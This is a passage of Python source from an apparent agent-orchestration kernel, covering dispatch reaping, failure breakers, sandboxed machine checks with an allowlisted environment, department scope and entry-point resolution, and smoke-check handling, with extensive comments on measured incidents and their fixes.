                # healthy while its every dispatch crashed. The row carries `schedule_id`
                # precisely so this does not have to be reconstructed.
                drow = self.wconn.execute("SELECT schedule_id FROM dispatches WHERE id=?",
                                          (dispatch_id,)).fetchone()
                sid = drow["schedule_id"] if drow else None
                # THE SCHEDULE'S OWN STAGE, NOT A HARDCODED "execute". Measured live 2026-11-23: a
                # `research` wake whose dispatch reaped as a crash was gated at stage `execute`,
                # and every success the wake then had cleared its OWN stage (`research`) -- so the
                # write and the read never met, and the gate's only exit was the Chair's
                # `release()`. A schedule whose stage is NULL dispatches for a template, where
                # `task_id` carries the stage; keep the fallback.
                _stage = "execute"
                if sid:
                    _srow = self.wconn.execute("SELECT stage FROM schedules WHERE id=?",
                                               (sid,)).fetchone()
                    _stage = (_srow["stage"] or "execute") if _srow else "execute"
                # THE DISPATCH BOUNDARY IS NOT THE EXECUTION BOUNDARY. A dispatch that died is one
                # retry, not zero -- the distinction is what the failure IS, and the boundary is
                # the only thing that is always present. `disposition_for` was written for exactly
                # this arm and had no caller, so the arm was unreachable code that read as policy.
                mode, budget = _bk.disposition_for("dispatch", cls)
                key = f"schedule:{sid}" if sid else task_id
                if key:
                    b = _bk.Breaker(self.wconn)
                    # ONE RETRY, NOT ONE STRIKE. `disposition_for("dispatch", ...)` returns
                    # (operational, 1): a crash is an EVENT, and one crash is not a pattern. The
                    # retry_after is what makes the gate open at n >= retry_after + 1 rather than
                    # on the first failure -- budget 0 would have gated every schedule on its
                    # first crash, and nothing clears a gate on a clock.
                    if mode == "operational":
                        b.record_failure(key, _stage, mode, retry_after=budget,
                                         note=(why_text or "dispatch died")[:400],
                                         check_id=self.breaker_check_for(cls))
                    elif sid:
                        _bk.record_run_outcome(self.wconn, task_id or sid, "failed", cls,
                                               check=self.breaker_check_for(cls),
                                               _subject_override=f"schedule:{sid}",
                                               _stage_override=_stage)
                    elif task_id:
                        _bk.record_run_outcome(self.wconn, task_id, "failed", cls,
                                               check=self.breaker_check_for(cls))
        except sqlite3.Error as e:
            self._dispatch_log(f"could not record the outcome of {dispatch_id}: {e}")
        return {"recorded": True}

    def _reap_dead_dispatches(self) -> list[dict]:
        """Close out dispatches that started and never reported (IG-3's pre-claim reaper).

        The heartbeat writes the dispatch row BEFORE it spawns the child, so a child that dies on the
        way to `claim` -- an OOM kill, a SIGKILL, a crash in the interpreter itself -- leaves a row
        with `finished_at IS NULL` forever. `doctor dispatch.dead` COUNTS those, but until now nothing
        CLOSED them, so the count only grew (the live instance carried 28) and any schedule slot a
        dead dispatch wedged stayed wedged.

        The reaper runs in the tick's pre-chain (beside `sweep_leases` / `revert_stale_probes`) and
        closes each dead dispatch as `crashed` via the SAME `record_dispatch` path the child's own
        death-report would have used: the outcome vocabulary stays closed, the breaker sees the
        failure (schedule subject), and the dead count stops growing. A row younger than the
        threshold is NOT reaped -- it may be mid-claim; an already-finished row is left. Reaping is
        best-effort and contained by the housekeeping fault boundary, like every other pre-chain step.
        """
        cutoff = (datetime.now(timezone.utc) - timedelta(minutes=15)).strftime("%Y-%m-%dT%H:%M:%S.%fZ")
        try:
            rows = self.wconn.execute(
                "SELECT id, spawned_at, schedule_id FROM dispatches WHERE finished_at IS NULL AND spawned_at<? "
                "ORDER BY spawned_at LIMIT 200", (cutoff,)).fetchall()
        except sqlite3.Error:
            return []
        # A DEAD DISPATCH OLDER THAN THE SCHEDULE'S OWN CADENCE IS NOT A CRASH, IT IS A STALE ROW.
        # Measured live 2026-11-23: five dispatches spawned 2026-11-21T14:01 sat `finished_at IS
        # NULL` for ~36 HOURS and were all reaped at 02:05 on 11-23 -- while every one of those
        # schedules had run SUCCEEDED many times since (02:01, 01:45, 01:15, ...). The reaper's
        # record_dispatch drives the breaker on the schedule subject, so reaping a 36-hour-old row
        # GATED five working schedules at 02:05 and only the Chair's release() can clear them.
        #
        # Two conditions, because the reaper's job is to close a child that died on the way to
        # claim -- not to judge a row that has been superseded:
        #   1. NOT REAPED IF THE SUBJECT SUCCEEDED AFTER IT. A later success is proof the schedule
        #      is alive; the dead row is history, not a live failure.
        #   2. NOT REAPED AT ALL PAST A CEILING. A row that old is a bookkeeping artefact: closing
        #      it as a crash would blame the schedule for something that stopped being true hours
        #      ago. Leaving it is what `doctor dispatch.dead` is for.
        stale_ceiling = (datetime.now(timezone.utc) - timedelta(hours=6)).strftime("%Y-%m-%dT%H:%M:%S.%fZ")
        reaped = []
        for r in rows:
            if r["spawned_at"] < stale_ceiling:
                continue
            if r["schedule_id"] and self._subject_succeeded_since(r["schedule_id"], r["spawned_at"]):
                continue
            try:
                self.record_dispatch(r["id"], "crashed",
                                     "reaped: dispatched and never claimed a run (the child died before "
                                     "it could report its own death)")
                reaped.append(r["id"])
            except Exception:
                continue
        return [{"trigger": "dispatch_reaper", "reaped": len(reaped)}] if reaped else []

    def _subject_succeeded_since(self, schedule_id: str, since: str) -> bool:
        """Did this schedule produce a SUCCEEDED run at or after `since`?

        The one question that tells a dead dispatch from a superseded one. Answered through
        `dispatches.schedule_id` -> `runs`, the same join `subject_keys_for` uses, so the reaper
        reads the schedule's own history rather than re-deriving it.
        """
        try:
            row = self.wconn.execute(
                "SELECT 1 FROM runs r JOIN dispatches d ON d.run_id = r.id "
                "WHERE d.schedule_id = ? AND r.status = 'succeeded' AND r.started_at >= ? LIMIT 1",
                (schedule_id, since)).fetchone()
        except sqlite3.Error:
            return False   # a question that cannot be answered is not a success
        return row is not None

    def _dispatch_subject(self, dispatch_id: str) -> str | None:
        """The task this dispatch was for, resolved through the run, or None.

        `dispatches` has no `task_id`: a dispatch row names a SCHEDULE, an employee, a stage and
        (once one was claimed) a run. The task is on the run, so it is reached through `run_id` --
        and a dispatch that crashed before claiming has no task at all, which is why the schedule
        on the row is the subject that must carry the gate.
        """
        row = self.wconn.execute(
            "SELECT r.task_id FROM dispatches d JOIN runs r ON r.id=d.run_id WHERE d.id=?",
            (dispatch_id,)).fetchone()
        return row["task_id"] if row else None

    @staticmethod
    def _classify_failure_text(why: str) -> str | None:
        """A failure class from a reason string, or None.

        The classifier's own vocabulary is the authority; a string nothing matches is NULL, which the
        breaker treats as one retry and then a gate naming the unknown -- not as a class it guessed.
        """
        if not why:
            return None
        low = why.lower()
        for cls in vocab.FAILURE_CLASSES:
            if cls.replace("_", " ") in low:
                return cls
        return None

    def _dispatch_log(self, line: str) -> None:
        """One line in the dispatch log -- the file that had no consumer until the row existed."""
        try:
            self.home.runtime_dir.mkdir(parents=True, exist_ok=True)
            with open(self.home.runtime_dir / "dispatch.log", "a") as fh:
                fh.write(f"{now()} {line}\n")
        except OSError:
            pass

    def _spawn_dispatch(self, employee_id: str, stage: str | None, schedule_id: str) -> None:
        did = self.begin_dispatch(schedule_id, employee_id, stage)
        self._spawn([sys.executable, "-m", "holon", "--home", str(self.home.root), "dispatch", "--as", employee_id,
                     "--schedule", schedule_id, "--dispatch-id", did] + (["--stage", stage] if stage else []))

    def _spawn(self, cmd: list[str]) -> None:
        log = self.home.runtime_dir / "dispatch.log"
        with open(log, "a") as fh:
            subprocess.Popen(cmd, stdout=fh, stderr=subprocess.STDOUT, stdin=subprocess.DEVNULL, start_new_session=True,
                             env={**os.environ, **kernel_env(self.home)})

    # ── machine checks: acceptance a command can decide, run by the kernel, not by an agent ──
    def checks_for(self, work: dict) -> list[str]:
        """The commands this work must pass, as a plain list (the order they run in)."""
        return [c for c, _ in self.check_specs(work)]

    def check_specs(self, work: dict) -> list[tuple[str, float]]:
        """(command, timeout) pairs, each carrying the budget DECLARED for it.

        The declarations exist and were read by nothing. The live instance sets
        `timeout = 120` on all four `[checks.class.<name>]` entries, while `run_checks` passed
        `checks.timeout_s` -- 600 -- for every command regardless of where it came from. So a
        class that declares a tight budget ran with the loose one, and the declared value was
        decoration: measured 2026-11-16, `run_checks` read `self.config["checks"]["timeout_s"]`
        and never consulted `class.<name>.timeout` or `dept.<slug>.timeout`.

        The three sources keep their own budgets, and the global is the default for a command
        whose section names none. A class budget is the tightest thing the operator declared
        about that class, so it applies to that class's commands and not to the global ones.
        """
        c = self.config.get("checks", {})
        default = float(c.get("timeout_s") or 0)
        slug = self._dept_slug(work.get("dept_id"))
        klass = (c.get("class") or {}).get(work.get("task_class") or "", {})
        dept = (c.get("dept") or {}).get(slug, {}) if slug else {}

        def budget(section: dict) -> float:
            t = section.get("timeout")
            return float(t) if t else default

        return ([(cmd, default) for cmd in c.get("commands", [])]
                + [(cmd, budget(dept)) for cmd in dept.get("commands", [])]
                + [(cmd, budget(klass)) for cmd in klass.get("commands", [])])

    def _check_env(self) -> dict:
        """The kernel's environment for a command it runs itself: an ALLOWLIST, not a denylist.

        It used to be the whole environment minus three credential names. Measured 2026-11-12 on
        a script-lane command: the command saw HOLON_CHAIR_KEY_FILE, AWS_SECRET_ACCESS_KEY and a
        provider API key, read the Chair key out of the first, read work.db and memory.db, and a
        fragment of the Chair key landed IN THE WORK'S OWN OUTPUT — which the heartbeat writes
        into the database and into a report nobody reads. The script lane runs unattended, so the
        token-less lane was the most privileged path in the kernel: it carried more than any body
        gets. A body gets an allowlist (`kernel_env`); a command the kernel runs gets the same one.
        """
        return {**kernel_env(self.home), "HOLON_HOME": str(self.home.root)}

    def run_checks(self, work: dict) -> list[dict]:
        """Run the work's checks in its workdir. Every result is posted on the work (the verifier reads it
        in its context) and logged as an event; the caller turns a failure into rework."""
        # N-4 (Hydrogen IG-2): A MACHINE CHECK RUNS IN AN AGENT-AUTHORED WORKDIR. `_exec` already
        # routes it through the isolation runner when a boundary exists, but its fallback runs the
        # command as a plain subprocess of the KERNEL process -- i.e. as the Chair user. On the
        # fresh-install default (isolation absent) that is an AI-influenced process executing with the
        # Chair's privileges, the exact escalation the trust boundary exists to prevent. Refuse rather
        # than silently degrade: an operator who genuinely wants unisolated checks (a scratch home, a
        # test fixture) says so with `[allow_unisolated_exec]`, and the default is to stop. The
        # posture is also named by `doctor` (isolation.runner / a dedicated finding), so a silent
        # fallback cannot be the thing that ships.
        checks_cfg = self.config.get("checks") or {}
        sandbox_mode = str(checks_cfg.get("sandbox") or "none").lower()
        sandbox_image = str(checks_cfg.get("sandbox_image") or "python:3.12-slim")
        oci_isolated = sandbox_mode in ("docker", "podman")
        if not self.isolation and not oci_isolated and not (self.config.get("healing") or {}).get("allow_unisolated_exec"):
            raise PermissionError(
                "machine checks would run as the Chair user: the isolation boundary is absent, so a "
                "`[checks]` command in an agent-authored workdir executes with the kernel's own "
                "privileges. Stand the boundary up (`holon isolation apply`), enable `[checks] sandbox`, or set "
                "`[healing] allow_unisolated_exec = true` in holon.toml to run unisolated "
                "deliberately (a scratch instance or a test).")
        cmds = self.check_specs(work)
        workdir = self._run_workdir(None, work)
        if not cmds or not workdir or not Path(workdir).is_dir():
            return []
        cache_reusable = bool(checks_cfg.get("cache_reusable"))
        fp = None
        rel_scope: list[str] = []
        rules_digest = ""
        if cache_reusable:
            import hashlib
            plan = self.work.approved_plan(work["id"])
            writes = ((plan or {}).get("output") or {}).get("body", {}).get("writes") or []
            rel_scope = [w for w in writes if isinstance(w, str) and w and "://" not in w]
            if rel_scope:
                rules_digest = hashlib.sha256(
                    json.dumps([(c, int(t)) for c, t in cmds], sort_keys=True).encode()
                ).hexdigest()
                instruction = f"{work.get('title') or ''}\n{work.get('intent') or ''}\n{work.get('acceptance') or ''}"
                try:
                    fp = staleness.compute_validation_fingerprint(
                        Path(workdir), rel_scope, rules_digest=rules_digest, instruction=instruction
                    )["fingerprint"]
                    hit = self.validation_cache.lookup(fp)
                    if hit and hit["results"] and all(r.get("ok") for r in hit["results"]):
                        reused = [{**r, "reused": True} for r in hit["results"]]
                        summary = ", ".join(f"`{r['command']}` ok [cached]" for r in reused)
                        with write_txn(self.wconn):
                            self.work._event("task", work["id"], None, None, f"checks: {summary}", actor="kernel")
                        return reused
                except ValueError:
                    fp = None
        results = []
        for cmd, timeout in cmds:
            if oci_isolated and not self.isolation:
                from holon.execution import sandbox as _sandbox
                code, out, err = _sandbox.run_isolated(
                    ["sh", "-lc", cmd],
                    workdir,
                    runtime=sandbox_mode,
                    image=sandbox_image,
                    env={**self._check_env(), "HOLON_WORK_ID": work["id"]},
                    timeout_s=int(timeout),
                )
                tail = out + err
            else:
                code, tail = self._exec(cmd, workdir, {"HOLON_WORK_ID": work["id"]}, int(timeout))
            tail = tail[-1500:]
            results.append({"command": cmd, "exit_code": code, "ok": code == 0, "tail": tail.strip()})
        if cache_reusable and fp and rel_scope and results and all(r.get("ok") for r in results):
            self.validation_cache.record(
                fp, work_id=work["id"], scope=rel_scope, results=results, rules_digest=rules_digest
            )
        summary = ", ".join(f"`{r['command']}` {'ok' if r['ok'] else 'FAILED (' + str(r['exit_code']) + ')'}"
                            for r in results)
        dept = self._dept_slug(work.get("dept_id"))
        with write_txn(self.wconn):
            self.work._event("task", work["id"], None, None, f"checks: {summary}", actor="kernel")
            self.work._message("kernel", "Machine checks after execution: " + summary + "".join(
                f"\n\n`{r['command']}` (exit {r['exit_code']}):\n```\n{r['tail'][-600:]}\n```" for r in results),
                f"dept:{dept}" if dept else "org", kind="channel", task_id=work["id"])
        return results

    # ── scope: what a department's employees may reach beyond their work's workdir ──
    def scope(self, dept_slug: str | None) -> dict:
        """The effective reach for a department: [scope] plus [scope.dept.<slug>], plus what every
        pooled unit grants (U2). A pooled unit's roots join `read_roots` — presence and reads, never
        the pen (BYLAWS §14) — and, when the department already has a terminal fence (`commands` or
        `act_commands`, whichever exists), its services' entry-point binaries join that fence. `name` is the slug when the department has its own
        section, else "org"; harness adapters build one sandbox per name."""
        base = self.config.get("scope", {})
        own = (base.get("dept") or {}).get(dept_slug) if dept_slug else None
        merged = {k: [*base.get(k, []), *((own or {}).get(k, []))] for k in ("roots", "commands", "act_commands")}
        pooled = units.pooled_by(self.wconn, dept_slug) if dept_slug else []
        merged["read_roots"] = [r for u in pooled for r in u["roots"]]
        binaries = [s["command"].split()[0] for u in pooled for s in u["services"] if s.get("command")]
        for key in ("commands", "act_commands"):
            # only a fence that exists: an empty list means ungoverned, and deriving one out of
            # pooling would refuse every other command the department runs (R-05) — and the act
            # fence is a fence too, so an act_commands-only department gets the binaries (red-team)
            if merged[key]:
                merged[key] = list(dict.fromkeys(merged[key] + binaries))
        merged["roots"] = [str(Path(r).expanduser()) for r in merged["roots"]]
        merged["read_roots"] = [str(Path(r).expanduser()) for r in merged["read_roots"]]
        return {"name": dept_slug if own is not None else "org", **merged}

    def scopes(self) -> list[dict]:
        """Every distinct scope: "org" first, then one per department with a [scope.dept.<slug>] section."""
        return [self.scope(None)] + [self.scope(s) for s in sorted((self.config.get("scope", {}).get("dept") or {}))]

    def scope_fingerprint(self) -> str:
        import hashlib
        return hashlib.sha256(json.dumps(self.scopes(), sort_keys=True).encode()).hexdigest()[:12]

    # ── a department's entry points: what it runs, declared in one place ──
    #
    # `scope()` answers "what may this department touch". This answers the other half --
    # "what does it run" -- which nothing answered. The two together are the department:
    # reach plus surface. Declaring them is what lets `holon dept` list a department's
    # commands instead of an agent guessing a filename, and what lets lint fail when a
    # script appears that nobody declared.
    def dept_entrypoints(self, dept_slug: str | None = None) -> list[dict]:
        """Every declared entry point: {dept, name, help, command, argv, path, exists}.

        `command` is a string split with `shlex` (never a shell), so a declaration
        cannot smuggle a pipeline or a redirect. `path` is the first argv token resolved
        against the department's roots, and `exists` is the lint's handle: a declaration
        naming a missing file is a declared surface that cannot run.
        """
        import shlex
        declared = self.config.get("dept") or {}
        slugs = [dept_slug] if dept_slug else sorted(declared)
        out: list[dict] = []
        for slug in slugs:
            block = declared.get(slug)
            if not isinstance(block, dict):
                continue
            entries = block.get("entrypoints") or []
            if not isinstance(entries, list):
                continue
            for raw in entries:
                if not isinstance(raw, dict):
                    continue
                name = str(raw.get("name") or "").strip()
                command = str(raw.get("command") or "").strip()
                if not name or not command:
                    continue
                # A declaration may carry the argv its script REQUIRES. Measured
                # 2026-11-16: 8 of the 17 live declarations died on invocation -- 7 at the
                # script's own argparse (a required --domain/--url the declaration never
                # supplied) and 1 on empty stdin. A declared address that cannot be run as
                # declared is worse than no address, because the listing says it works.
                raw_args = raw.get("args") or []
                default_args = [str(a) for a in raw_args] if isinstance(raw_args, list) else []
                try:
                    argv = shlex.split(command)
                except ValueError:
                    argv = command.split()
                head = argv[0] if argv else ""
                # Resolve a relative declaration to the path it names.
                #
                # Measured twice on 2026-11-16, because both obvious rules are wrong:
                #  * taking the first scope root where the file EXISTS and falling back to
                #    the instance root otherwise made a MISSING script resolve to a
                #    different path than the error names, and the `dept run` fence then
                #    measured one tree while execution used another;
                #  * taking the first root unconditionally broke every live declaration,
                #    because the instance spells them instance-relative
                #    (`departments/<slug>/scripts/x.py`) and the root is already
                #    `<home>/departments/<slug>`, so joining produced a DOUBLED root and
                #    every entry point reported missing.
                # So: try the instance root first (the spelling the instance uses), then
                # each department root (the spelling a department-relative declaration
                # uses), and take the first candidate that exists. A declaration naming
                # nothing that exists resolves to the instance-root candidate, so the
                # error reports the path an operator would expect to create.
                # WHICH TOKEN IS THE SCRIPT. An interpreter prefix is legitimate
                # (`/usr/bin/python3 scripts/build.py`), and taking argv[0] made the
                # INTERPRETER the entry point: the declaration passed the existence check
                # while the script it names was missing, and the scope fence measured
                # /usr/bin/python3 rather than the department's file. Measured
                # 2026-11-16: `/usr/bin/python3 scripts/nope.py` with no such file
                # reported exists=True and lint was silent.
                tokens = [tok for tok in argv if tok]
                script_tok = next(
                    (tok for tok in tokens if tok.endswith((".py", ".sh"))),
                    head)
                path = Path(script_tok).expanduser() if script_tok else None
                if path is not None and not path.is_absolute():
                    roots = [Path(r) for r in self.scope(slug).get("roots") or []]
                    candidates = [self.home.root / path, *[r / path for r in roots]]
                    path = next((c for c in candidates if c.exists()), candidates[0])
                out.append({
                    "dept": slug,
                    "name": name,
                    "help": str(raw.get("help") or ""),
                    "command": command,
                    "argv": argv,
                    "args": default_args,
                    "path": str(path) if path else "",
                    # is_file(), not exists(): a directory named `scripts` satisfied
                    # exists() and read as a declared, runnable entry point.
                    "exists": bool(path and path.is_file()),
                })
        return out

    def dept_entrypoint(self, dept_slug: str, name: str) -> dict:
        """One declared entry point, or LookupError naming what does exist."""
        found = [e for e in self.dept_entrypoints(dept_slug) if e["name"] == name]
        if not found:
            have = ", ".join(e["name"] for e in self.dept_entrypoints(dept_slug)) or "none"
            raise LookupError(f"no entry point {name!r} in {dept_slug}; declared: {have}")
        return found[0]

    # ── smoke: the infrastructure a department runs on, checked before its agents run ──
    def smoke_checks(self, dept: str | None = None) -> list[dict]:
        """Every declared smoke check, including a `retired` flag when the operator declares the
        check's subject gone: {dept, name, cmd, critical, timeout, reason, retired, retired_reason}.
        The runner honours it (it reports rather than executes), and `holon smoke` prints it."""
        sm = self.config.get("smoke", {})
        found: list[tuple] = [(None, c) for c in sm.get("checks") or []]
        # A unit's own declared `health` probe is a smoke check, named `<unit>:<service>`.
        # Two consumers were already built for that name and nothing wrote it (red-team, 2026-10-24):
        # `integrity/doctor`'s C3 warning looks up `failed.get(f"{slug}:{service}")`, and
        # `capabilities/context` marks a route `(down)` from that same name. Both read a key the
        # producer never emitted, so a unit declaring `health = "kosmos --version"` was an
        # operator told their probe was being watched while no duty ever ran it -- the whole C3
        # fix was a consumer with no producer, the same failure mode as Fix 4's.
        # Derived, not declared: an operator adds a capability and the probe appears, and it
        # cannot go stale, because the manifest it comes from is the thing being checked.
        # Scoped so a unit nobody pools contributes no noise, but the default org-wide sweep
        # covers EVERY pooled unit. When a department IS named, the sweep narrows to what that
        # department pools, which is the set a failing probe is actually relevant to.
        pooled: list[str] = [r["slug"] for r in self.wconn.execute(
            "SELECT DISTINCT u.slug FROM unit_edges e JOIN units u ON u.slug = e.slug"
            " WHERE e.kind='pool'").fetchall()]
        if dept:
            pooled = [r["slug"] for r in self.wconn.execute(
                "SELECT DISTINCT u.slug FROM unit_edges e JOIN units u ON u.slug = e.slug"
                " WHERE e.kind='pool' AND (e.other=? OR e.other='*')", (dept,)).fetchall()]
        try:
            for slug in pooled:
                for s in self.wconn.execute("SELECT service, health FROM unit_services"
                                            " WHERE slug=? AND trim(coalesce(health, '')) <> ''",
                                            (slug,)).fetchall():
                    found.append((dept, {"name": f"{slug}:{s['service']}", "cmd": s["health"],
                                      "critical": False,
                                      "reason": f"{slug}'s declared probe for its"
                                                f" `{s['service']}` route"}))
        except Exception:
            pass  # a smoke report must never be blocked by a probe the kernel failed to read
        for slug, sub in (sm.get("dept") or {}).items():
            if dept and slug != dept:
                continue
            found += [(slug, c) for c in sub.get("checks") or []]
            if sub.get("file"):
                f = Path(sub["file"]).expanduser()
                try:
                    found += [(slug, c) for c in tomllib.loads(f.read_text()).get("checks") or []]
                except (OSError, tomllib.TOMLDecodeError) as e:
                    found.append((slug, {"name": f"smoke file {f}", "cmd": f"echo {shlex.quote(str(e))}; false",
                                         "critical": True, "reason": "the department's smoke manifest must load"}))
        # A check's own provenance: the department declares its reach, and a check whose command
        # names nothing inside it is a check about somewhere else. Measured 2026-11-04 on the live
        # instance closing G14: 12 of `career-pipeline`'s 20 checks run scripts that live in the
        # operator's other stack, and six of them fail. A stack-B path defect became
        # `smoke.critical` on A's doctor, and the incident it opened has sat open since
        # 2026-10-30 -- five days of the Chair's board carrying an error that is nobody's work
        # on this side. The two stacks are separate programs (AGENTS.md law 10) and law 2 keeps a
        # harness name out of here, so this never names a system: it asks the department what it
        # owns and reports a check that lives outside it.
        #
        # Derived, not declared, on the same agnostic signal as `reach()`: a department's own
        # scope roots. An unparsable command yields no paths and therefore reads as outside,
        # which is the safe direction -- a command nobody can parse is not one we can excuse, and
        # the finding stays visible as a warning rather than being silenced as a pass.
        return [{"dept": d, "name": c.get("name") or c.get("cmd", "?"), "cmd": c.get("cmd", "false"),
                 "critical": bool(c.get("critical")), "timeout": int(c.get("timeout") or sm.get("timeout_s") or 60),
                 "reason": c.get("reason", ""),
                 # `retired` survives the projection: the runner reads it above, and a field the
                 # projection drops is a field the runner never sees, so the arm is dead code.
                 "retired": bool(c.get("retired")),
                 "retired_reason": c.get("retired_reason") or c.get("reason", ""),
                 "elsewhere": self._check_elsewhere(d, c.get("cmd", ""))} for d, c in found]

    def _check_elsewhere(self, dept: str | None, cmd: str) -> bool:
        """True when the command names paths and NONE of them is inside the department's reach.

        A command naming no path at all is not elsewhere: it is a probe of a service or a binary
        on PATH (`genome doctor`, `curl http://127.0.0.1:20128/v1/models`), and calling that
        "somewhere else" would silence the only checks that watch a department's runtime.
        Measured 2026-11-04 on the live instance closing G14: the first draft answered "outside"
        for a command with no path, so the real A-side failure in the guard's own fixture was
        downgraded to a warning -- this rule over-reaching in exactly the direction it exists to
        prevent. So the shape is: paths were named, and every one of them is somewhere else.

        Derived, not declared, on the same agnostic signal as `reach()`: the department's own
        scope roots. Nothing here names a system or a stack (law 2 and law 10: this derivation
        never says what "somewhere else" is, only that it is not what this department declared).
        """
        roots = [Path(r).expanduser() for r in (self.scope(dept).get("roots") or []) if r]
        if not roots:
            return False   # a department declaring no reach owns nothing to be outside of
        # Scan the command as text, not as tokens: a path hidden inside a quoted script body is
        # still a path. Measured 2026-11-04 against the live corpus: `career-pipeline`'s
        # `apply-job-ashby-import` runs `python3 -c "... expanduser('~/organism/.../apply_job.py')"
        # and `shlex.split` hands the whole body back as ONE token beginning with `import`, so a
        # token scan saw only `/usr/bin/python3` and graded the department's own failing script as
        # "somewhere else". Tokens also lose a quoted path containing a space.
        #
        # Env-var prefixes are expanded before the scan, because the live corpus spells paths that
        # way: measured 2026-11-04, four of `career-pipeline`'s checks name their tree only as
        # `$HOME/<...>`, and a regex that only recognises `/` and `~/` finds NO path in them at
        # all -- so a failing one reads as "a probe, not elsewhere" and stays an A-side critical
        # error. `$HOME` is the only variable the corpus uses, so the expansion is a one-name
        # map; an unknown variable is deliberately NOT substituted, because guessing could move a
        # path we cannot see. (A variable the shell would resolve to a different tree than we do
        # is a case for the command to name the path outright.)
        cmd = cmd or ""
        for name in ("$HOME", "${HOME}"):
            if name in cmd:
                cmd = cmd.replace(name, str(Path.home()))
        raw_paths = re.findall(r"(?:^|[\s'\"=(:;])((?:/|~/)[\w@.+~-]+(?:/[\w@.+~-]+)*/?)", cmd)
        saw_path = False
        for raw in raw_paths:
            try:
                p = Path(raw).expanduser()
            except (RuntimeError, OSError):
                continue   # an unexpandable token is not a path
            saw_path = True
            if any(p == r or r in p.parents for r in roots):
                return False
        return saw_path

    def run_smoke(self, dept: str | None = None) -> list[dict]:
        """Run the smoke checks (as the agent user under isolation: they exercise what agents use), in the
        department's first scope root (else the instance), and remember the results for the gate."""
        results = []
        for c in self.smoke_checks(dept):
            # A RETIRED CHECK IS NOT A FAILING CHECK, AND IT USED TO BE ONE. Twelve blocks in the
            # live estate's own `holon.toml` declare themselves RETIRED or Demoted in their reason
            # field -- "the organism genome contract governs organism pools; this department now
            # lives in the Holon instance" -- and the runner had no concept of that state, so each
            # one still EXECUTED, still failed on paths that no longer exist, and still opened a
            # breaker. MEASURED 2026-11-26: 6 of the 10 failing checks are retired or superseded,
            # and they hold **3,570 refusals** of real ready work. A check whose subject is gone is
            # a row to delete, and until it is deleted it must REPORT as retired rather than
            # execute against a deleted path -- the operator can then see "6 retired" instead of
            # "6 failing" and tell a live fault from a dead check.
            if c.get("retired"):
                results.append({**c, "ok": None, "retired": True, "exit_code": None,
                                "tail": c.get("retired_reason") or c.get("reason") or "",
                                "seconds": 0.0})
                continue
            # writable scope roots only: a department whose only reach is pooled has no root it may
            # write smoke artifacts into, so its checks run in the instance root (the explicit
            # decision R-06 asks for — a pooled root is read-only, never a smoke cwd)
            roots = self.scope(c["dept"])["roots"] if c["dept"] else []
            cwd = next((r for r in roots if Path(r).is_dir()), str(self.home.root))
            started = datetime.now(timezone.utc)
            code, out = self._exec(c["cmd"], cwd, {}, c["timeout"])
            results.append({**c, "ok": code == 0, "exit_code": code, "tail": out.strip()[-600:],
                            "seconds": round((datetime.now(timezone.utc) - started).total_seconds(), 2)})
        if not dept:
            with write_txn(self.wconn):
                self.wconn.execute("INSERT OR REPLACE INTO settings VALUES ('smoke', ?)",
                                   (json.dumps({"ts": now(), "results": results}),))
        return results

    def smoke_results(self, max_age_min: float | None = None) -> list[dict]:
        """The last smoke results; re-run when older than `max_age_min` (default [smoke] every_min)."""
        raw = self._setting("smoke")
        ts, rows = _smoke_payload(raw)
        age = float(self.config["smoke"]["every_min"] if max_age_min is None else max_age_min)
        fresh = ts and ts > (datetime.now(timezone.utc) - timedelta(minutes=age)).strftime(
            "%Y-%m-%dT%H:%M:%S.%fZ")
        if fresh:
            return rows
        # Read-only mode: the cache is stale or absent and re-running would write it. Running the
        # checks is not the doctor's job when it cannot record them, and a probe that leaves state
        # behind is exactly what `--mode ro` promises not to be (2026-10-30: `holon --home …
        # --mode ro doctor` died at this INSERT on a live instance, so the read-only door closed
        # off the one instrument that says whether the boundary is on). Serve the stale cache --
        # the findings are then labelled, not invented -- and report the staleness to the caller.
        if self.readonly:
            return rows
        return self.run_smoke() if self.smoke_checks() else []

    def smoke_verdict_ts(self) -> str | None:
        """When the smoke results being served were measured, as the cache records it.

        `smoke_results()` either re-runs the checks -- so its answer is as of now -- or serves the
        cache, so its answer is as of `ts`. It returned only the rows, and the one fact that tells
        those two apart was read to decide between them and then dropped. The read-only door is
        where that matters: it serves a stale cache on purpose, and `doctor` is the instrument an
        agent trusts to say how old its own answer is. A caller that cannot date a verdict cannot
        tell a live one from a two-day-old one, and both read as "the live state".
        """
        raw = self._setting("smoke")
        # A timestamp is returned only when it is a STRING: this method's answer is interpolated
        # into the doctor's message, so a numeric `ts` used to reach the operator as
        # "measured at 12345". Same reader as the other two -- see `_smoke_payload`.
        ts, _ = _smoke_payload(raw)
        return ts

    def smoke_blocked(self) -> list[str]:
        """Departments whose agents wait: a critical check of theirs, or one for everyone, failed last time.
        The incident department is never blocked, so it can fix what broke. Uses the cache only: the gate
        never runs commands inside a claim."""
        raw = self._setting("smoke")
        # One reader for the whole family (see `_smoke_payload`): a cache whose `results` is an
        # object rather than a list blocks nobody, rather than raising inside the claim gate.
        # This is the reader an agent's claim goes through, which is why it cannot be the one
        # that assumes the most.
        _, rows = _smoke_payload(raw)
        # A RETIRED CHECK BLOCKS NOBODY. `run_smoke` marks one `ok=None, retired=True`, and this
        # line tested `not r.get("ok")` -- so a check the operator had marked gone was read as a
        # failing critical check, and THIS gate, the one an agent's claim goes through, refused
        # the work. That is the same defect `cli.py`'s printer reproduced until `4904c03` and
        # `doctor.py` reproduced until `873d5af`: the value's truthiness read as the item's state.
        failed = [r for r in rows if r.get("critical") and not r.get("retired")
                  and r.get("ok") is False]
        if not failed:
            return []
        everyone = any(r.get("dept") is None for r in failed)
        slugs = {r.get("dept") for r in failed if r.get("dept")}
        spare = self.config["healing"]["incident_dept"]
        return [d["id"] for d in self.org.depts() if d["slug"] != spare and (everyone or d["slug"] in slugs)]

    # ── budgets: how much work a department may have in flight, and start per day ──
    def budget(self, dept_slug: str | None) -> dict:
        b = {k: v for k, v in self.config.get("budget", {}).items() if k != "dept"}
        if dept_slug:
            for k, v in self.config.get("budget", {}).get("dept", {}).get(dept_slug, {}).items():
                # A CEILING may only be TIGHTENED by a department override. The merge was
                # `dict.update`, so the department's value replaced the organization's, and
                # "last write wins" meant the LAST of the two decided -- the department's. A
                # per-target override that can only ever loosen a shared bound is not an override,
                # it is an escape: the organization sets `[budget] max_running_per_dept = 2` to
                # bound total load across the estate and one department declares 5, so the estate
                # read 5. `min` makes the direction one-way, and `0` needs no special case -- it is
                # the smallest value a ceiling can hold and is already what "no cap" means, so
                # `min(2, 0)` is 0 and the documented escape survives.
